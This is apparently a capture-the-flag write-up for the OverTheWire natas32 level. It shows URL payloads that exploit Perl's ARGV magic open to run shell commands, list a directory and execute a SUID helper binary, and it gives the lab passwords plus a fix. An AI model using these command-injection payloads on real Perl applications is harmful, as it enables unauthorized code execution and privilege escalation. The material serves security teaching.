INSTRUCTION:

http://natas32.natas.labs.overthewire.org
username: natas32   password: no1vohsheCaiv3ieH4em1ahchisainge
Looks identical to natas31 (perl CSV upload). Goal: natas33 password.

SOLUTION:

this is the exact same perl ARGV / diamond-operator bug as natas31, the only difference is that this time the password isn't sitting in /etc/natas_webpass (or reading it isn't enough), there's a helper BINARY i need to run instead. so first i use the ARGV trick to LOOK AROUND, then to EXECUTE the binary.

1. same setup as natas31: file parameter = the string "ARGV", and put my command in the query string ending with "|" so perl executes it.
2. explore the app directory to find the helper:
   /index.pl?/bin/ls%20-la%20/var/www/natas/natas32/%20|
   -> i spot an executable called getpassword (it's a SUID binary that prints natas33's password).
3. run it:
   /index.pl?/var/www/natas/natas32/getpassword%20|
(again with the file field set to ARGV in the multipart upload.)

getpassword runs and prints:
shoogeiGa2yee3de6Aex8uaXeech5eey

password for natas33:
shoogeiGa2yee3de6Aex8uaXeech5eey

KNOWLEDGE:

same root cause as natas31 (perl <>/ARGV magic open => arbitrary command execution), shown as a progression: once you have command execution you don't just read one file, you enumerate the filesystem (ls) and run whatever you find, including SUID helper binaries that hold privileges/secrets the web user alone doesn't. real RCE is "run anything", not "read one file", and attackers pivot from a single primitive to full control of the box. fix: 3-arg open, drop the magic, and don't leave privileged helper binaries reachable.
